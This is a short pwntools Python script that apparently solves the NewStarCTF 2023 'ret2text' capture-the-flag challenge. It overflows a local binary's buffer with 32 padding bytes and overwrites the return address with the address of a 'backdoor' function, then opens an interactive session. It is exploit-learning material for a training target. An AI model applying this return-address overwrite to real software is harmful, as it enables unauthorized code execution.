from pwn import *

context(arch = 'amd64', log_level = 'debug')
q = process(r'E:\ctf\CTF2\PWN\[NewStarCTF 2023 公开赛道]ret2text\fd2e7f0a164a1d8cb8f2500e784fc08bff9ff95bb8468d5bc55e948097b192e7')
# backdoor	.text	00000000004011FB	00000033	00000008		R	.	.	.	.	.	B	.	.	.
payload = flat(b'a' * 32, p64(0x4011FB))
q.sendline(payload)
q.interactive()